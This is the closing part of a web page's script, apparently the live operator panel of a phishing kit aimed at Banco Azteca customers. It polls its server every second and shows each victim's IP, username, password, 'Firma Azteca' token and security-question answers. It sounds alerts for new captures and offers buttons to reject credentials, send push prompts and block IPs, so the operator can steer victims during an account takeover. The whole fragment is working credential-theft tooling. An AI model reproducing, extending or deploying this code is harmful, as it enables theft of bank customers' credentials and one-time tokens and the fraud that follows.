            for (let i = 0; i < ip.length; i++) {
                sum += ip.charCodeAt(i) * (i + 1);
            }
            let hue = Math.round((sum * 137.508) % 360);
            return {
                bg:     `hsla(${hue}, 90%, 55%, 0.22)`,
                border: `hsla(${hue}, 95%, 65%, 0.85)`,
                text:   `hsl(${hue}, 100%, 80%)`,
                glow:   `hsla(${hue}, 95%, 65%, 0.75)`
            };
        }

        function escapeHtml(text) {
            if (text === null || text === undefined) return '';
            return String(text).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#039;");
        }

        function generarTimer(tsToken, tsServidor) {
            const RADIO = 24;
            const CIRCUNFERENCIA = 2 * Math.PI * RADIO;
            
            if (tsToken === 0) {
                return `
                    <div class="timer-container vacio">
                        <div class="timer-circle-wrapper">
                            <svg class="timer-svg" viewBox="0 0 55 55">
                                <circle class="timer-bg-circle" cx="27.5" cy="27.5" r="${RADIO}"></circle>
                            </svg>
                            <div class="timer-number">—</div>
                        </div>
                        <span class="timer-label">Sin Token</span>
                    </div>
                `;
            }
            
            let transcurrido = tsServidor - tsToken;
            let restante = 30 - transcurrido;
            
            if (restante < -120) {
                return `
                    <div class="timer-container vacio">
                        <div class="timer-circle-wrapper">
                            <svg class="timer-svg" viewBox="0 0 55 55">
                                <circle class="timer-bg-circle" cx="27.5" cy="27.5" r="${RADIO}"></circle>
                            </svg>
                            <div class="timer-number">FIN</div>
                        </div>
                        <span class="timer-label">Finalizado</span>
                    </div>
                `;
            }
            
            if (restante > 0) {
                let porcentaje = restante / 30;
                let dashOffset = CIRCUNFERENCIA * (1 - porcentaje);
                return `
                    <div class="timer-container corriendo">
                        <div class="timer-circle-wrapper">
                            <svg class="timer-svg" viewBox="0 0 55 55">
                                <circle class="timer-bg-circle" cx="27.5" cy="27.5" r="${RADIO}"></circle>
                                <circle class="timer-progress-circle" cx="27.5" cy="27.5" r="${RADIO}"
                                    stroke-dasharray="${CIRCUNFERENCIA}"
                                    stroke-dashoffset="${dashOffset}"></circle>
                            </svg>
                            <div class="timer-number">${restante}<span class="timer-unidad">s</span></div>
                        </div>
                        <span class="timer-label">Esperar</span>
                    </div>
                `;
            }
            
            return `
                <div class="timer-container listo">
                    <div class="timer-circle-wrapper">
                        <svg class="timer-svg" viewBox="0 0 55 55">
                            <circle class="timer-bg-circle" cx="27.5" cy="27.5" r="${RADIO}"></circle>
                            <circle class="timer-progress-circle" cx="27.5" cy="27.5" r="${RADIO}"
                                stroke-dasharray="${CIRCUNFERENCIA}"
                                stroke-dashoffset="0"></circle>
                        </svg>
                        <div class="timer-number">✓</div>
                    </div>
                    <span class="timer-label">Enviar</span>
                </div>
            `;
        }

        let ultimoTotal = 0;
        let ultimosTokens = 0;
        let primeraCarga = true;

        function actualizarPanel() {
            fetch('panel.php?ajax_datos=1', {
                cache: 'no-store',
                headers: { 'Cache-Control': 'no-cache' }
            })
            .then(response => response.json())
            .then(data => {
                let lineas = data.lineas || [];
                let ips_bloqueadas = data.bloqueados || [];
                let respuestas1_map = data.respuestas1_map || {};
                let respuestas2_map = data.respuestas2_map || {};
                let actividad = data.actividad || {};
                let tiempos_token = data.tiempos_token || {};
                let p1_global = data.pregunta1_global || '';
                let p2_global = data.pregunta2_global || '';
                let ts_servidor = data.timestamp_servidor || Math.floor(Date.now() / 1000);
                let container = document.getElementById('clientes-container');

                if (lineas.length === 0) {
                    container.innerHTML = '<div class="empty-state">// NO DATA CAPTURED //</div>';
                    ultimoTotal = 0;
                    ultimosTokens = 0;
                    primeraCarga = false;
                    return;
                }

                let tokensActuales = lineas.filter(l => l.includes('Firma Azteca / Token:')).length;

                if (!primeraCarga) {
                    if (lineas.length > ultimoTotal) reproducirAudio('login');
                    if (tokensActuales > ultimosTokens) reproducirAudio('token');
                }
                primeraCarga = false;

                ultimoTotal = lineas.length;
                ultimosTokens = tokensActuales;

                let clientes = {};
                lineas.forEach(linea => {
                    let partes = linea.split(" | ");
                    let fila = { ip: 'Desconocida', usuario: 'Desconocido', clave: '', token: 'Pendiente' };
                    partes.forEach(parte => {
                        if (parte.includes('IP:')) fila.ip = parte.replace('IP:', '').trim();
                        if (parte.includes('Usuario/Cuenta:')) fila.usuario = parte.replace('Usuario/Cuenta:', '').trim();
                        if (parte.includes('Clave:')) fila.clave = parte.replace('Clave:', '').trim();
                        if (parte.includes('Firma Azteca / Token:')) fila.token = parte.replace('Firma Azteca / Token:', '').trim();
                    });
                    if (!clientes[fila.usuario] || fila.token !== 'Pendiente') {
                        clientes[fila.usuario] = fila;
                    }
                });

                let html = '';
                Object.keys(clientes).reverse().forEach(usr => {
                    let info = clientes[usr];
                    let ip_cliente = info.ip;
                    let c = colorForIP(ip_cliente);
                    
                    let esta_bloqueada = ips_bloqueadas.map(i => i.trim()).includes(ip_cliente.trim());
                    let bloqueoBadge = esta_bloqueada ? '<span class="badge-bloqueada">⛔</span>' : '';
                    
                    let resp1 = respuestas1_map[usr] || '';
                    let resp2 = respuestas2_map[usr] || '';
                    let resp1Class = resp1 ? '' : 'vacio';
                    let resp2Class = resp2 ? '' : 'vacio';
                    let resp1Text = resp1 || '// Esperando //';
                    let resp2Text = resp2 || '// Esperando //';
                    
                    let ultimaActividad = actividad[usr] || 0;
                    let difSegundos = ts_servidor - ultimaActividad;
                    let enVivo = difSegundos >= 0 && difSegundos <= 8;
                    let statusClass = enVivo ? 'status-en-vivo' : 'status-desconectado';
                    let statusText = enVivo ? 'EN VIVO' : 'DESCONECTADO';
                    
                    let tsToken = tiempos_token[usr] || 0;
                    let timerHtml = generarTimer(tsToken, ts_servidor);
                    
                    let tieneToken = (tsToken !== 0);
                    
                    let btnBloqueo = esta_bloqueada 
                        ? `<a href="panel.php?accion=desbloquear_ip&ip=${encodeURIComponent(ip_cliente)}" class="btn-accion-mini btn-unblock-ip">🔓 UNBLOCK</a>`
                        : `<a href="panel.php?accion=bloquear_ip&ip=${encodeURIComponent(ip_cliente)}" class="btn-accion-mini btn-block-ip">⛔ BLOCK IP</a>`;

                    html += `
                        <div class="cliente-card" style="border-left-color: ${c.border}; box-shadow: 0 0 15px ${c.glow};">
                            <div class="campo">
                                <span class="campo-label">IP ${bloqueoBadge}</span>
                                <span class="valor-ip" style="background: ${c.bg}; color: ${c.text}; border: 1px solid ${c.border}; text-shadow: 0 0 6px ${c.glow};">${escapeHtml(ip_cliente)}</span>
                            </div>
                            
                            <div class="campo">
                                <span class="campo-label">Usuario</span>
                                <span class="campo-valor valor-usuario" style="color: ${c.text}; text-shadow: 0 0 6px ${c.glow};">${escapeHtml(info.usuario)}</span>
                            </div>
                            
                            <div class="campo">
                                <span class="campo-label">Clave</span>
                                <span class="campo-valor">${escapeHtml(info.clave)}</span>
                            </div>
                            
                            <div class="campo">
                                <span class="campo-label">Token Push</span>
                                <span class="campo-valor valor-token">${escapeHtml(info.token)}</span>
                            </div>
                            
                            ${timerHtml}
                            
                            <div class="campo-preguntas">
                                <div class="preg-resp-item ${resp1Class}">
                                    <span class="pr-preg">P1:</span>
                                    <span class="pr-texto-preg">${escapeHtml(p1_global || '—')}</span>
                                    <span class="pr-arrow">→</span>
                                    <span class="pr-resp">${escapeHtml(resp1Text)}</span>
                                </div>
                                <div class="preg-resp-item ${resp2Class}">
                                    <span class="pr-preg">P2:</span>
                                    <span class="pr-texto-preg">${escapeHtml(p2_global || '—')}</span>
                                    <span class="pr-arrow">→</span>
                                    <span class="pr-resp">${escapeHtml(resp2Text)}</span>
                                </div>
                            </div>
                            
                            <div class="estado-cliente">
                                <span class="campo-label">Estado</span>
                                <span class="status-indicator ${statusClass}">
                                    <span class="status-dot"></span>
                                    ${statusText}
                                </span>
                            </div>
                            
                            <div class="acciones">
                                <a href="panel.php?accion=login_invalido" 
                                   class="btn-accion-mini btn-cred" 
                                   onclick="return confirm('¿Marcar credenciales como INVÁLIDAS?');">
                                   🚫 CRED
                                </a>
                                <button onclick="enviarPush('${escapeHtml(info.usuario).replace(/'/g, "\\'")}', ${tieneToken})"
                                        class="btn-accion-mini btn-push"
                                        style="cursor:pointer; font-family:inherit;">
                                   🔄 PUSH
                                </button>
                                ${btnBloqueo}
                            </div>
                        </div>
                    `;
                });

                container.innerHTML = html;
            })
            .catch(err => console.log("Error de sincronización", err));
        }

        actualizarPanel();
        setInterval(actualizarPanel, 1000);
    </script>
</body>
</html>
